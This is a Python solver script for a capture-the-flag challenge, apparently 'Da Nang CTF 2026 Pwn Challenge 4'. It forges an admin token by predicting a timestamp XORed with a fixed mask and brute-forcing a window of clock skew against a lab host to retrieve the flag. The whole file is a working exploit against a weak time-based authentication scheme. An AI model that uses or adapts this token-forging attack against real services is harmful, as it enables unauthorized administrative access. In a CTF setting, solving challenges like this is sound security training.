#!/usr/bin/env python3
"""Solver for Da Nang CTF 2026 - Pwn Challenge 4.

The admin token is derived from the current Unix timestamp:
    token = "VIP-%08X" % ((uint32_t)time(NULL) ^ 0xDEADBEEF)

The verifier recomputes the value instead of validating a persistent token, so
we try a small time window to absorb clock skew and network delay.
"""

import argparse
import re
import socket
import time

MASK = 0xDEADBEEF
FLAG_RE = re.compile(rb"flag\{[^}\r\n]+\}")


def recv_until(sock: socket.socket, needle: bytes, timeout: float = 1.5) -> bytes:
    sock.settimeout(timeout)
    data = bytearray()
    while needle not in data:
        chunk = sock.recv(4096)
        if not chunk:
            break
        data.extend(chunk)
    return bytes(data)


def try_admin(host: str, port: int, token: str) -> bytes:
    with socket.create_connection((host, port), timeout=3) as sock:
        recv_until(sock, b"> ")
        sock.sendall(b"2\n")
        recv_until(sock, b"premium token: ")
        sock.sendall(token.encode() + b"\n")

        sock.settimeout(1.0)
        out = bytearray()
        while True:
            try:
                chunk = sock.recv(4096)
            except socket.timeout:
                break
            if not chunk:
                break
            out.extend(chunk)
        return bytes(out)


def offsets(window: int):
    yield 0
    for i in range(1, window + 1):
        yield i
        yield -i


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("host", nargs="?", default="172.31.102.101")
    ap.add_argument("port", nargs="?", type=int, default=10150)
    ap.add_argument("--window", type=int, default=8,
                    help="seconds of clock skew to try in both directions")
    args = ap.parse_args()

    for off in offsets(args.window):
        # Refresh the base time on every attempt so second-boundary changes do
        # not make the remaining candidates stale.
        ts = int(time.time()) + off
        token = f"VIP-{((ts & 0xffffffff) ^ MASK):08X}"
        print(f"[*] offset={off:+d} ts={ts} token={token}")

        try:
            out = try_admin(args.host, args.port, token)
        except (OSError, TimeoutError) as exc:
            print(f"[-] connection failed: {exc}")
            continue

        m = FLAG_RE.search(out)
        if m:
            print(f"[+] accepted token: {token}")
            print(f"[+] {m.group().decode()}")
            return 0

    print("[-] no valid token in the selected time window")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
